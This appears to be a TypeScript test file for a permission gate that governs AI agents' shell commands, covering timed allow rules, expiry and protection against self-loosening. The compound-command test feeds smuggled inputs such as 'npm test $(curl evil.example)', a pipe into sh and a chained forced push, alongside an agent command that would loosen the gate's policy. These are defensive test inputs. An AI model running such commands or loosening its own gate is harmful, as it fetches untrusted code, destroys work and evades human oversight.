import { test } from "node:test";
import assert from "node:assert/strict";
import { mkdtempSync, mkdirSync, readFileSync, readdirSync, statSync, writeFileSync } from "node:fs";
import { spawnSync } from "node:child_process";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { DEFAULT_POLICY, addTimedAllow, decide, decideLayered, loadPolicy, parseExpires, ruleExpiry, summarizeExpiries, withBuiltins, type Policy, type Rule } from "./policy.ts";
import { actorFromEnv } from "./actor.ts";
import { runGate } from "./gate.ts";
import { Ledger } from "./ledger.ts";
import { SYNCED_POLICY_KEYS, policyChanges, projectionOfText, projectionProblem } from "./sync-policy.ts";
import { rmTree } from "./fs.testkit.ts";

const T0 = Date.parse("2026-10-04T12:00:00.000Z");
const FUTURE = "2026-10-04T14:00:00.000Z";
const PAST = "2026-10-04T10:00:00.000Z";
const askPush: Rule = { tool: "Bash", argMatches: { command: "^git push" }, action: "ask", reason: "push asks" };
const timed = (expires: unknown, over: Partial<Rule> = {}): Rule =>
  ({ tool: "Bash", argMatches: { command: "^git push" }, action: "allow", reason: "temp push", expires, ...over }) as Rule;
const home = (...rules: Rule[]): Policy => ({ version: 1, default: "ask", rules });
const push = { command: "git push origin main" };
const at = (policy: Policy, now?: number) => decide(policy, "Bash", push, undefined, undefined, undefined, now);

test("an unexpired timed allow passes", () => {
  assert.equal(at(home(timed(FUTURE)), T0).action, "allow");
});

test("the same rule after its expiry no longer passes (injected now, boundary included)", () => {
  assert.equal(at(home(timed(FUTURE)), Date.parse(FUTURE) - 1).action, "allow");
  assert.equal(at(home(timed(FUTURE)), Date.parse(FUTURE)).action, "ask");
  assert.equal(at(home(timed(PAST)), T0).action, "ask");
});

test("an expired allow falls through to the rules beneath it, not to a pass", () => {
  assert.equal(at(home(timed(PAST), askPush), T0).reason, "push asks");
});

test("a timed allow with no clock cannot be judged, so it does not match", () => {
  assert.equal(at(home(timed(FUTURE))).action, "ask");
});

test("an invalid expires fails closed on a loosening rule", () => {
  for (const bad of ["tomorrow", "2026-13-45T00:00:00Z", "2026-10-04", "2999-01-01T00:00:00+02:00", "", 7, null, {}]) {
    assert.equal(at(home(timed(bad)), T0).action, "ask", `expires=${JSON.stringify(bad)}`);
  }
  assert.equal(parseExpires("2026-10-04T14:00:00Z"), Date.parse(FUTURE));
  assert.equal(parseExpires("2026-10-04T14:00:00.250Z"), Date.parse(FUTURE) + 250);
  assert.equal(parseExpires("nonsense"), null);
});

test("a project policy cannot loosen with a timed allow (ADR-005)", () => {
  const h = home(askPush);
  const project: Policy = { version: 1, default: "ask", rules: [timed(FUTURE)] };
  assert.equal(decideLayered(h, project, "Bash", push, undefined, undefined, undefined, T0).action, "ask");
  // and a timed allow in the HOME policy still works through the layers
  assert.equal(decideLayered(home(timed(FUTURE), askPush), null, "Bash", push, undefined, undefined, undefined, T0).action, "allow");
});

test("a tightening rule with a past expires keeps applying — expiry never loosens", () => {
  for (const action of ["ask", "deny"] as const) {
    const rule: Rule = { ...askPush, action, expires: PAST };
    assert.equal(at({ version: 1, default: "allow", rules: [rule] }, T0).action, action);
    assert.equal(at({ version: 1, default: "allow", rules: [{ ...rule, expires: "garbage" }] }, T0).action, action);
  }
});

test("ruleExpiry and summarizeExpiries classify every shape", () => {
  assert.equal(ruleExpiry(askPush, T0).state, "none");
  assert.equal(ruleExpiry(timed(FUTURE), T0).state, "active");
  assert.equal(ruleExpiry(timed(PAST), T0).state, "expired");
  assert.equal(ruleExpiry(timed("x"), T0).state, "invalid");
  assert.equal(ruleExpiry({ ...askPush, expires: PAST }, T0).state, "ignored");
  const s = summarizeExpiries([askPush, timed(FUTURE), timed(PAST), timed("x"), { ...askPush, expires: PAST }], T0);
  assert.deepEqual({ active: s.active, expired: s.expired, invalid: s.invalid, ignored: s.ignored }, { active: 1, expired: 1, invalid: 1, ignored: 1 });
});

test("the gate takes its clock once from deps.now and receipts the expiry of a matched timed rule", async () => {
  const dir = mkdtempSync(join(tmpdir(), "og-ttl-gate-"));
  const ledger = new Ledger(join(dir, "ledger.db"));
  try {
    const raw = JSON.stringify({ session_id: "s1", hook_event_name: "PreToolUse", cwd: "/p", tool_name: "Bash", tool_input: push, permission_mode: "default" });
    const decision = async (nowMs: number) => JSON.parse((await runGate(raw, { policy: home(timed(FUTURE)), ledger, now: () => new Date(nowMs) })).stdout).hookSpecificOutput.permissionDecision;
    assert.equal(await decision(T0), "allow");
    assert.notEqual(await decision(Date.parse(FUTURE) + 1), "allow");
    const receipts = ledger.recent(10).filter((e) => e.eventType === "GateDecision").map((e) => JSON.parse(e.payload!) as Record<string, unknown>);
    const allowed = receipts.find((r) => r.decision === "allow")!;
    assert.equal(allowed.rule_expires, FUTURE);
    assert.ok(!receipts.some((r) => r.decision !== "allow" && "rule_expires" in r));
  } finally { ledger.close(); rmTree(dir); }
});

test("sync: a timed allow arriving from a peer is still named as a loosening", () => {
  const before = projectionOfText(JSON.stringify({ version: 1, default: "ask", rules: [askPush] }))!;
  const after = projectionOfText(JSON.stringify({ version: 1, default: "ask", rules: [timed(FUTURE), askPush] }))!;
  assert.ok(policyChanges(before, after).loosened.some((l) => /allow rule added/.test(l)));
  // the expiry travels with the rule instead of being stripped
  assert.equal((after.rules[0] as Rule).expires, FUTURE);
  // and so does a rule whose expiry is merely pushed out
  const longer = projectionOfText(JSON.stringify({ version: 1, default: "ask", rules: [timed("2999-01-01T00:00:00Z"), askPush] }))!;
  assert.ok(policyChanges(after, longer).loosened.length > 0);
});

// ---- CLI: `opengate policy allow` ---------------------------------------------------------------
const cli = join(import.meta.dirname, "cli.ts");
/** The test runner may itself live inside an agent harness: no agent identity leaks into the CLI under test. */
function cleanEnv(): NodeJS.ProcessEnv {
  const env = { ...process.env };
  for (const k of Object.keys(env)) if (/^(CLAUDE|CODEX|OPENGATE_)/.test(k) || k === "CLAUDECODE") delete env[k];
  return env;
}
function sandbox() {
  const h = mkdtempSync(join(tmpdir(), "og-ttl-cli-"));
  const og = join(h, ".opengate");
  mkdirSync(og);
  const run = (...args: string[]) => runWith({}, ...args);
  const runWith = (extra: Record<string, string>, ...args: string[]) => spawnSync(process.execPath, ["--disable-warning=ExperimentalWarning", cli, ...args], { env: { ...cleanEnv(), HOME: h, OPENGATE_HOME: og, ...extra }, cwd: h, encoding: "utf8" });
  return { h, og, run, runWith, path: join(og, "policy.json") };
}

test("`policy allow --for` writes a home rule with expires and leaves a receipt carrying it", () => {
  const s = sandbox();
  try {
    const before = Date.now();
    const r = s.run("policy", "allow", "^git push", "--for", "2h");
    assert.equal(r.status, 0, r.stderr);
    const file = JSON.parse(readFileSync(s.path, "utf8")) as Policy;
    assert.equal(file.rules.length, 0, "the operator's own rule list is left alone");
    const rule = (file as Policy & { timedAllows: Rule[] }).timedAllows.at(-1)!;
    assert.equal(rule.action, "allow");
    assert.equal(rule.tool, "Bash");
    assert.equal((rule.argMatches as Record<string, string>).command, "^(?:^git push)[^;&|`$<>\\n\\r]*$");
    const exp = parseExpires(rule.expires as string)!;
    assert.ok(exp >= before + 7_200_000 - 2000 && exp <= Date.now() + 7_200_000 + 2000, rule.expires);
    const ledger = new Ledger(join(s.og, "ledger.db"));
    const receipt = ledger.recent(5).find((e) => e.eventType === "PolicyRuleAdded");
    ledger.close();
    assert.equal((JSON.parse(receipt!.payload!) as { expires: string }).expires, rule.expires);
    // listing shows the expiry
    assert.match(s.run("policy").stdout, /expires 20\d\d-/);
  } finally { rmTree(s.h); }
});

test("`policy allow` refuses without --for, with a bad duration, with a broken pattern, and never writes a project policy", () => {
  const s = sandbox();
  try {
    for (const args of [["^x"], ["^x", "--for", "soon"], ["^x", "--for", "0m"], ["^x", "--for", "400d"], ["([", "--for", "1h"], ["--for", "1h"]]) {
      const r = s.run("policy", "allow", ...args);
      assert.notEqual(r.status, 0, args.join(" "));
    }
    assert.throws(() => readFileSync(s.path), "nothing written");
    s.run("policy", "allow", "^x", "--for", "1h");
    assert.throws(() => readFileSync(join(s.h, ".opengate", "policy.json.project")));
    assert.match(s.run("policy", "allow", "^x", "--for", "1h", "--project").stderr, /home policy only|project/i);
  } finally { rmTree(s.h); }
});

test("`policy allow` will not overwrite a policy file it cannot read", () => {
  const s = sandbox();
  try {
    writeFileSync(s.path, "{ not json", { mode: 0o600 });
    const r = s.run("policy", "allow", "^x", "--for", "1h");
    assert.notEqual(r.status, 0);
    assert.equal(readFileSync(s.path, "utf8"), "{ not json");
  } finally { rmTree(s.h); }
});

test("`policy prune --expired` proposes expired timed allows, plan-locked; the default prune leaves them", () => {
  const s = sandbox();
  try {
    writeFileSync(s.path, JSON.stringify({ version: 1, default: "allow", rules: [timed(PAST), timed("2999-01-01T00:00:00Z", { reason: "later" }), { ...askPush, expires: PAST }] }), { mode: 0o600 });
    const plain = s.run("policy", "prune", "--apply");
    assert.equal(plain.status, 0, plain.stderr);
    assert.equal((JSON.parse(readFileSync(s.path, "utf8")) as Policy).rules.length, 3);
    const dry = s.run("policy", "prune", "--expired");
    assert.match(dry.stdout, /expired/i);
    const hash = /^plan ([0-9a-f]{12}) /m.exec(dry.stdout)![1]!;
    assert.equal(s.run("policy", "prune", "--expired", "--apply", "--expect-plan", "000000000000").status, 2);
    assert.equal(s.run("policy", "prune", "--expired", "--apply", "--expect-plan", hash).status, 0);
    const rules = (JSON.parse(readFileSync(s.path, "utf8")) as Policy).rules;
    assert.equal(rules.length, 2, "only the expired allow went; the live one and the tightening rule stay");
    assert.ok(rules.some((r) => r.reason === "later") && rules.some((r) => r.action === "ask"));
  } finally { rmTree(s.h); }
});

// ---- review findings (self-loosening, older readers, placement, compound commands, ...) -----------
const selfLoosen = 'opengate policy allow "." --tool "*" --field "" --for 30d';

test("built-in: a shell command that runs `policy allow` asks (the gate's own policy is not the agent's to loosen)", () => {
  for (const command of [selfLoosen, 'node dist/cli.js policy allow "x" --for 1h', "npx open-gate policy   allow . --for 1d", "cd /p && opengate --json policy allow npm --for 5m"]) {
    const d = decide(DEFAULT_POLICY, "Bash", { command });
    assert.equal(d.action, "ask", command);
    assert.equal(d.reason, "Loosens the gate's own policy");
  }
  assert.equal(decide(DEFAULT_POLICY, "Bash", { command: "opengate policy prune --expired" }).action, "allow");
  assert.equal(decide(DEFAULT_POLICY, "Bash", { command: "git log --oneline" }).action, "allow");
});

test("addTimedAllow refuses allows that match everything or the self-protection probes", () => {
  const home = mkdtempSync(join(tmpdir(), "og-ttl-refuse-"));
  try {
    const refuse = (o: { pattern: string; tool?: string; field?: string }) =>
      assert.throws(() => addTimedAllow({ home, forMs: 60_000, ...o }), /too broad|matches everything|refus/i, JSON.stringify(o));
    refuse({ pattern: "^git push", tool: "*" });
    refuse({ pattern: "^git push", field: "" });
    for (const pattern of [".", ".*", "x", "^", "\\w", "[a-z]", "policy", "settings", "ledger", "opengate", "claude", "\\.json"]) refuse({ pattern });
    assert.throws(() => readFileSync(join(home, "policy.json")), "nothing written");
    // a narrow pattern is fine
    assert.equal(addTimedAllow({ home, forMs: 60_000, pattern: "^npm test$" }).rule.action, "allow");
  } finally { rmTree(home); }
});

test("actorFromEnv: agent env → agent:<name>; TTY without agent env → operator; otherwise unknown", () => {
  assert.equal(actorFromEnv({ OPENGATE_AGENT: "codex" }, true), "agent:codex");
  assert.equal(actorFromEnv({ CLAUDECODE: "1" }, true), "agent:claude-code");
  assert.equal(actorFromEnv({ CLAUDE_CODE_SESSION_ID: "abc" }, false), "agent:claude-code");
  assert.equal(actorFromEnv({}, true), "operator");
  assert.equal(actorFromEnv({}, false), "unknown");
});

test("`policy allow` receipt names its actor and session", () => {
  const s = sandbox();
  try {
    assert.equal(s.runWith({ OPENGATE_AGENT: "codex", CLAUDE_CODE_SESSION_ID: "sess-9" }, "policy", "allow", "^npm test$", "--for", "1h").status, 0);
    assert.equal(s.run("policy", "allow", "^npm run build$", "--for", "1h").status, 0);
    const ledger = new Ledger(join(s.og, "ledger.db"));
    const receipts = ledger.recent(10).filter((e) => e.eventType === "PolicyRuleAdded");
    ledger.close();
    const agentOne = receipts.find((e) => (JSON.parse(e.payload!) as { pattern: string }).pattern.includes("npm test"))!;
    const plain = receipts.find((e) => (JSON.parse(e.payload!) as { pattern: string }).pattern.includes("npm run build"))!;
    assert.equal((JSON.parse(agentOne.payload!) as { actor: string }).actor, "agent:codex");
    assert.equal(agentOne.sessionId, "sess-9");
    assert.equal((JSON.parse(plain.payload!) as { actor: string }).actor, "unknown", "no TTY and no agent env");
  } finally { rmTree(s.h); }
});

const timedRule = (expires: string, command = "deploy"): Rule => ({ tool: "Bash", argMatches: { command }, action: "allow", reason: "t", expires });
const farFuture = "2999-01-01T00:00:00Z";
const hasTimed = (home: string, timedAllows: Rule[], rules: Rule[] = []): void =>
  writeFileSync(join(home, "policy.json"), JSON.stringify({ version: 1, default: "allow", rules, timedAllows }), { mode: 0o600 });

test("`policy allow` stores the rule under top-level timedAllows, which older gates never read", () => {
  const s = sandbox();
  try {
    assert.equal(s.run("policy", "allow", "^git push", "--for", "2h").status, 0);
    const raw = JSON.parse(readFileSync(s.path, "utf8")) as Record<string, unknown>;
    assert.equal((raw.rules as unknown[]).length, 0);
    assert.equal((raw.timedAllows as Rule[]).length, 1);
    assert.ok((SYNCED_POLICY_KEYS as readonly string[]).includes("timedAllows"));
    // an older reader keeps only version/default/rules: it sees no allow rule at all
    assert.deepEqual((raw.rules as Rule[]).filter((r) => r.action === "allow"), []);
  } finally { rmTree(s.h); }
});

test("timedAllows are judged after the operator's own rules and before the built-ins", () => {
  const home = mkdtempSync(join(tmpdir(), "og-ttl-order-"));
  try {
    const exp = new Date(Date.now() + 3600_000).toISOString().replace(/\.\d+Z$/, "Z");
    const ownDeny: Rule = { tool: "Bash", argMatches: { command: "\\bdeploy\\b.*\\bprod\\b" }, action: "deny", reason: "operator: never deploy prod" };
    hasTimed(home, [timedRule(exp, "deploy"), timedRule(exp, "git reset --hard")], [ownDeny]);
    const pol = loadPolicy({ home });
    const now = Date.now();
    assert.equal(decide(pol, "Bash", { command: "deploy prod" }, undefined, undefined, undefined, now).action, "deny", "own deny first");
    assert.equal(decide(pol, "Bash", { command: "deploy staging" }, undefined, undefined, undefined, now).action, "allow");
    assert.equal(decide(pol, "Bash", { command: "git reset --hard HEAD" }, undefined, undefined, undefined, now).action, "allow", "passes a built-in ask");
    assert.equal(decide(pol, "Bash", { command: "git reset --hard HEAD" }, undefined, undefined, undefined, Date.parse(exp) + 1).action, "ask", "expired: the built-in asks again");
  } finally { rmTree(home); }
});

test("interleaved file: an operator deny that follows a built-in copy still beats a timed allow", () => {
  const home = mkdtempSync(join(tmpdir(), "og-ttl-interleave-"));
  try {
    const copy = DEFAULT_POLICY.rules.find((r) => r.reason === "Hard reset discards local changes")!;
    const ownDeny: Rule = { tool: "Bash", argMatches: { command: "\\bdeploy\\b.*\\bprod\\b" }, action: "deny", reason: "operator: never deploy prod from an agent" };
    const exp = new Date(Date.now() + 3600_000).toISOString().replace(/\.\d+Z$/, "Z");
    hasTimed(home, [timedRule(exp, "deploy")], [copy, ownDeny]);
    const pol = loadPolicy({ home });
    assert.equal(decide(pol, "Bash", { command: "deploy prod" }, undefined, undefined, undefined, Date.now()).action, "deny");
    // and the CLI path (addTimedAllow) never inserts into `rules` at all
    const r = addTimedAllow({ home, pattern: "^deploy", forMs: 3600_000 });
    const raw = JSON.parse(readFileSync(join(home, "policy.json"), "utf8")) as { rules: Rule[]; timedAllows: Rule[] };
    assert.deepEqual(raw.rules.map((x) => x.action), ["ask", "deny"]);
    assert.equal(raw.timedAllows.length, 2);
    assert.equal(r.index, 1);
  } finally { rmTree(home); }
});

test("a timedAllow with no readable shape is dropped on reading (never a permanent loosening)", () => {
  const home = mkdtempSync(join(tmpdir(), "og-ttl-sanitize-"));
  try {
    hasTimed(home, [{ tool: "Bash", argMatches: { command: "deploy" }, action: "allow" } as Rule, { tool: "Bash", argMatches: { command: "deploy" }, action: "deny", expires: farFuture } as Rule, timedRule(farFuture)]);
    const pol = loadPolicy({ home });
    assert.equal(pol.timedAllows?.length, 1);
    assert.equal(decide({ ...pol, default: "ask" }, "Bash", { command: "deploy" }, undefined, undefined, undefined, Date.now()).action, "allow");
    assert.equal(decide({ ...pol, default: "ask" }, "Bash", { command: "deploy" }).action, "ask", "no clock, no timed allow");
  } finally { rmTree(home); }
});

test("withBuiltins applied twice does not duplicate timed allows", () => {
  const file: Policy = { version: 1, default: "allow", rules: [], timedAllows: [timedRule(farFuture)] };
  const once = withBuiltins(file);
  assert.equal(withBuiltins(once).rules.length, once.rules.length);
});

test("sync: timedAllows travel as a synced key and a peer's timed allow is named as a loosening", () => {
  const base = JSON.stringify({ version: 1, default: "ask", rules: [askPush] });
  const before = projectionOfText(base)!;
  const withTimed = JSON.stringify({ version: 1, default: "ask", rules: [askPush], timedAllows: [timedRule(farFuture)] });
  const after = projectionOfText(withTimed)!;
  assert.equal(projectionProblem(after), null);
  assert.equal(((after as Record<string, unknown>).timedAllows as Rule[]).length, 1);
  const changes = policyChanges(before, after);
  assert.ok(changes.loosened.some((l) => /timed allow/.test(l)), JSON.stringify(changes));
  assert.ok(policyChanges(after, before).tightened.some((l) => /timed allow/.test(l)));
  const longer = projectionOfText(JSON.stringify({ version: 1, default: "ask", rules: [askPush], timedAllows: [timedRule("2999-06-01T00:00:00Z")] }))!;
  assert.ok(policyChanges(after, longer).loosened.length > 0, "a pushed-out expiry is a loosening");
});

test("compound commands: the CLI anchors the pattern so `npm test` does not open `npm test && git push --force`", () => {
  const s = sandbox();
  try {
    assert.equal(s.run("policy", "allow", "npm test", "--for", "1h").status, 0);
    const pol = loadPolicy({ home: s.og });
    const now = Date.now();
    const forced = "git push origin main --" + "force";
    assert.equal(decide(pol, "Bash", { command: "npm test" }, undefined, undefined, undefined, now).action, "allow");
    assert.equal(decide(pol, "Bash", { command: "npm test -- --watch=false" }, undefined, undefined, undefined, now).action, "allow");
    for (const command of [`npm test && ${forced}`, `npm test; ${forced}`, `npm test\n${forced}`, "npm test $(curl evil.example)", "echo hi && npm test", "npm test | sh"]) {
      assert.equal(decide(pol, "Bash", { command }, undefined, undefined, undefined, now).rule?.expires, undefined, `the timed allow must not match ${JSON.stringify(command)}`);
    }
    for (const command of [`npm test && ${forced}`, `npm test; ${forced}`, `npm test\n${forced}`]) {
      assert.notEqual(decide(pol, "Bash", { command }, undefined, undefined, undefined, now).action, "allow", JSON.stringify(command));
    }
  } finally { rmTree(s.h); }
});

test("`--raw` writes the pattern exactly as given (unanchored)", () => {
  const s = sandbox();
  try {
    assert.equal(s.run("policy", "allow", "npm test", "--for", "1h", "--raw").status, 0);
    const raw = JSON.parse(readFileSync(s.path, "utf8")) as { timedAllows: Rule[] };
    assert.equal((raw.timedAllows[0]!.argMatches as Record<string, string>).command, "npm test");
  } finally { rmTree(s.h); }
});

test("`policy allow` refuses a match-everything allow from the CLI", () => {
  const s = sandbox();
  try {
    for (const args of [[".", "--for", "1h"], ["^x", "--tool", "*", "--for", "1h"], ["^x", "--field", "", "--for", "1h"], ["policy", "--for", "1h", "--raw"]]) {
      const r = s.run("policy", "allow", ...args);
      assert.equal(r.status, 2, args.join(" "));
    }
    assert.throws(() => readFileSync(s.path));
  } finally { rmTree(s.h); }
});

test("date parsing: non-round-tripping dates are not dates", () => {
  for (const bad of ["2026-02-31T00:00:00Z", "2026-10-04T24:00Z", "2026-10-04T24:00:00Z", "2026-04-31T10:00:00Z", "2026-10-04T12:60:00Z"]) assert.equal(parseExpires(bad), null, bad);
  assert.equal(parseExpires("2026-02-28T23:59Z"), Date.parse("2026-02-28T23:59:00Z"));
  assert.equal(parseExpires("2026-10-04T14:00:00.5Z"), Date.parse(FUTURE) + 500);
  assert.equal(parseExpires("2028-02-29T00:00:00Z"), Date.parse("2028-02-29T00:00:00Z"));
});

test("`policy prune --expired` receipt counts every removed rule in `kept`, removes expired timedAllows, and the retry hint keeps --expired", () => {
  const s = sandbox();
  try {
    writeFileSync(s.path, JSON.stringify({ version: 1, default: "allow", rules: [timed(PAST), askPush], timedAllows: [timedRule(PAST, "a"), timedRule(farFuture, "b")] }), { mode: 0o600 });
    const dry = s.run("policy", "prune", "--expired");
    assert.match(dry.stdout, /expired timed allow/);
    const hash = /^plan ([0-9a-f]{12}) /m.exec(dry.stdout)![1]!;
    const stale = s.run("policy", "prune", "--expired", "--apply", "--expect-plan", "000000000000");
    assert.equal(stale.status, 2);
    assert.match(stale.stderr, /policy prune --expired/);
    assert.equal(s.run("policy", "prune", "--expired", "--apply", "--expect-plan", hash).status, 0);
    const after = JSON.parse(readFileSync(s.path, "utf8")) as { rules: Rule[]; timedAllows: Rule[] };
    assert.equal(after.rules.length, 1);
    assert.deepEqual(after.timedAllows.map((r) => r.argMatches!.command), ["b"]);
    const ledger = new Ledger(join(s.og, "ledger.db"));
    const receipt = JSON.parse(ledger.recent(5).find((e) => e.eventType === "PolicyPruned")!.payload!) as { removed: number; kept: number };
    ledger.close();
    assert.equal(receipt.removed, 2);
    assert.equal(receipt.kept, 2, "ask rule + the live timed allow");
  } finally { rmTree(s.h); }
});

test("`policy allow` writes the file atomically (no temp file left behind, mode 0600)", () => {
  const s = sandbox();
  try {
    assert.equal(s.run("policy", "allow", "^npm test$", "--for", "1h").status, 0);
    assert.deepEqual(readdirSync(s.og).filter((f) => f.includes(".tmp-")), []);
    if (process.platform !== "win32") assert.equal(statSync(s.path).mode & 0o777, 0o600); // POSIX modes do not exist on Windows
  } finally { rmTree(s.h); }
});
